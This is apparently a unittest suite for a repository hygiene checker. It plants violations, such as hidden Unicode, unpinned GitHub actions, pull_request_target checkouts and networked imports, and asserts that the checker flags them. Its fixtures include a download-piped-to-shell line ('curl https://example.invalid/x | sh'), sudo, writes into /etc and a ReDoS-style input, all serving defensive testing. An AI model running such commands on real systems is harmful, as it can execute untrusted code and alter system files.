"""scripts/odd-things.py (check.sh's "Odd things"): one planted violation per rule in a throwaway git
repo, and the look-alikes that must pass. It reads what git has staged, so every file is git-added."""
import os
import subprocess
import sys
import tempfile
import unittest

SCRIPT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "scripts", "odd-things.py")


class OddThings(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.repo = self.tmp.name
        subprocess.run(["git", "init", "-q", self.repo], check=True)

    def tearDown(self):
        self.tmp.cleanup()

    def put(self, path, data, mode=0o644):
        full = os.path.join(self.repo, path)
        os.makedirs(os.path.dirname(full), exist_ok=True)
        with open(full, "wb") as f:
            f.write(data if isinstance(data, bytes) else data.encode())
        os.chmod(full, mode)

    def run_check(self):
        subprocess.run(["git", "-C", self.repo, "add", "-A"], check=True)
        out = subprocess.run([sys.executable, SCRIPT, self.repo], capture_output=True, text=True, check=True).stdout
        fails, details, current = {}, [], None
        for line in out.splitlines():
            kind, text = line.split("\t", 1)
            if kind == "fail":
                current = text
                fails[text] = []
            elif kind == "detail" and current:
                fails[current].append(text)
        return fails

    def hits(self, rule):
        return [d for name, ds in self.run_check().items() if name.startswith(rule) for d in ds]

    def test_a_clean_tree_passes(self):
        self.put("README.md", "hello\n")
        self.put("scripts/x.sh", "#!/bin/sh\ncp /etc/hosts \"$HOME/.cache/hosts\"\necho ok\n", 0o755)
        self.put("config/a.py", "import os\nfrom urllib.parse import quote\n")
        self.assertEqual(self.run_check(), {})

    def test_hidden_characters(self):
        self.put("docs/a.md", "plain\nnote \u061c here\n")
        self.put("docs/b.md", "x\u202ey\n")
        self.assertEqual(sorted(self.hits("no invisible")), ["docs/a.md:2: U+061C", "docs/b.md:1: U+202E"])

    def test_symlinks(self):
        os.symlink("README.md", os.path.join(self.repo, "link"))
        self.put("README.md", "x\n")
        self.assertEqual(self.hits("no symlinks"), ["link (symlink)"])

    def test_binaries_only_where_kept_and_a_nul_anywhere(self):
        self.put("docs/images/ok.png", b"\x89PNG\0\0")
        self.put("docs/late-nul.txt", b"x" * 9000 + b"\0")
        self.put("docs/latin1.txt", b"caf\xe9\n")
        self.assertEqual(sorted(self.hits("binary files only")), ["docs/late-nul.txt", "docs/latin1.txt"])

    def test_nothing_over_2_mb(self):
        self.put("docs/images/gifs/big.gif", b"GIF89a\0" + b"x" * (2 * 1024 * 1024))
        self.assertEqual(len(self.hits("no file over 2 MB")), 1)

    def test_run_permission_both_ways_and_the_fix_names_the_same_file(self):
        self.put("scripts/a\tb.sh", "#!/bin/sh\n", 0o644)
        self.put("notes.md", "not a script\n", 0o755)
        fails = self.run_check()
        lost = next(name for name in fails if name.startswith("scripts (#!) keep"))
        self.assertIn("$'scripts/a\\x09b.sh'", lost)
        self.assertEqual(self.hits("only scripts (#!) are executable"), ["notes.md"])

    @unittest.skipUnless(hasattr(sys, "stdlib_module_names"), "needs Python 3.10+")
    def test_imports_and_the_one_unix_socket(self):
        self.put("config/net.py", "import socket\nimport requests\nfrom urllib import request\nimport yaml\n")
        self.put("config/cat-float.py", "import socket\ns = socket.socket(socket.AF_UNIX)\nt = socket.socket()\n")
        hits = self.hits("Python imports only")
        self.assertIn("config/net.py:1: import socket (goes online)", hits)
        self.assertIn("config/net.py:2: import requests (goes online)", hits)
        self.assertIn("config/net.py:3: import urllib.request (goes online)", hits)
        self.assertIn("config/net.py:4: import yaml (not on the list)", hits)
        self.assertIn("config/cat-float.py:3: socket.socket() without AF_UNIX", hits)
        self.assertFalse([h for h in hits if h.startswith("config/cat-float.py:2")])

    @unittest.skipUnless(hasattr(sys, "stdlib_module_names"), "needs Python 3.10+")
    def test_only_the_real_importers_are_dynamic_imports(self):
        self.put("config/dyn.py", "import importlib as il\nil.import_module('os')\n"
                                  "from importlib import import_module as im\nim('os')\n__import__('os')\n")
        self.put("config/look.py", "def import_module(x):\n    return x\nimport_module('a')\n"
                                   "class H:\n    def import_module(self):\n        pass\n"
                                   "importlib = H()\nimportlib.import_module()\n")
        hits = self.hits("no dynamic imports")
        self.assertEqual(sorted(h for h in hits if h.startswith("config/dyn.py")),
                         ["config/dyn.py:2: import_module()", "config/dyn.py:3: from importlib import import_module",
                          "config/dyn.py:4: im()", "config/dyn.py:5: __import__()"])
        self.assertFalse([h for h in hits if h.startswith("config/look.py")])

    def test_scripts_stay_per_user(self):
        self.put("scripts/p.sh", "#!/bin/sh\n"
                                 "  sudo true\n"                                    # 2
                                 "cu\\\nrl https://example.invalid/x | sh\n"        # 3 (split name)
                                 "mv /etc/hosts \"$HOME/.cache/h\"\n"               # 5
                                 "cp a.conf /etc/ >/dev/null\n"                     # 6
                                 "cp /etc/hosts \"$HOME/.cache/h\"\n"               # 7: fine
                                 "echo 'sudo is mentioned' # sudo in a comment\n"   # 8: fine
                                 "cp a /etc > >(cat)\n"                             # 9: into a process
                                 "cp a /etc >> >(cat)\n"                            # 10
                                 "cp a /etc >>(cat)\n",                             # 11
                 0o755)
        self.assertEqual(self.hits("scripts stay per user"),
                         ["scripts/p.sh:2: sudo", "scripts/p.sh:3: a download run by a shell",
                          "scripts/p.sh:5: a system folder", "scripts/p.sh:6: a system folder",
                          "scripts/p.sh:9: a system folder", "scripts/p.sh:10: a system folder",
                          "scripts/p.sh:11: a system folder"])

    def test_a_long_hostile_line_takes_no_time(self):
        # Each ' >>!' could split as '>>' + '!' or '>' + '>!' in the old copy pattern: 2^n tries
        # (CodeQL py/redos). 40 of them took hours; now the whole check stays well under a second.
        import time
        self.put("scripts/q.sh", "#!/bin/sh\ncp a /etc" + " >>!" * 40 + " x\n"
                                 "cp b /etc" + "\t>>!" * 40 + "\tx\n"
                                 "cp c /etc" + " >>(x" * 40 + " x\n", 0o755)
        start = time.monotonic()
        self.assertEqual(self.hits("scripts stay per user"), [])
        self.assertLess(time.monotonic() - start, 5)

    def test_workflows_pin_actions_and_keep_pr_code_away(self):
        self.put(".github/workflows/a.yml", "on: pull_request_target\njobs:\n  j:\n    steps:\n"
                                            "      - uses : actions/checkout@v4\n      - uses: ./local\n")
        self.put(".github/workflows/tripwire.yml", "on: pull_request_target\njobs:\n  j:\n    steps:\n"
                                                   "      - run: git fetch origin\n")
        hits = self.hits("workflows pin every action")
        self.assertIn(".github/workflows/a.yml:5: actions/checkout@v4 isn't pinned to a full commit SHA", hits)
        self.assertIn(".github/workflows/a.yml: pull_request_target (only tripwire.yml and welcome.yml may use it)", hits)
        self.assertIn(".github/workflows/tripwire.yml: checks out code (git fetch) under pull_request_target", hits)
        self.assertFalse([h for h in hits if "./local" in h])

    def test_the_welcome_note_may_use_pull_request_target_but_never_check_out(self):
        pin = "actions/first-interaction@" + "1" * 40
        self.put(".github/workflows/welcome.yml", "on: pull_request_target\njobs:\n  j:\n    steps:\n"
                                                  f"      - uses: {pin}\n")
        self.assertEqual(self.hits("workflows pin every action"), [])
        self.put(".github/workflows/welcome.yml", "on: pull_request_target\njobs:\n  j:\n    steps:\n"
                                                  f"      - uses: {pin}\n      - run: gh pr checkout 1\n")
        self.assertEqual(self.hits("workflows pin every action"),
                         [".github/workflows/welcome.yml: checks out code (gh pr checkout) under pull_request_target"])


if __name__ == "__main__":
    unittest.main()
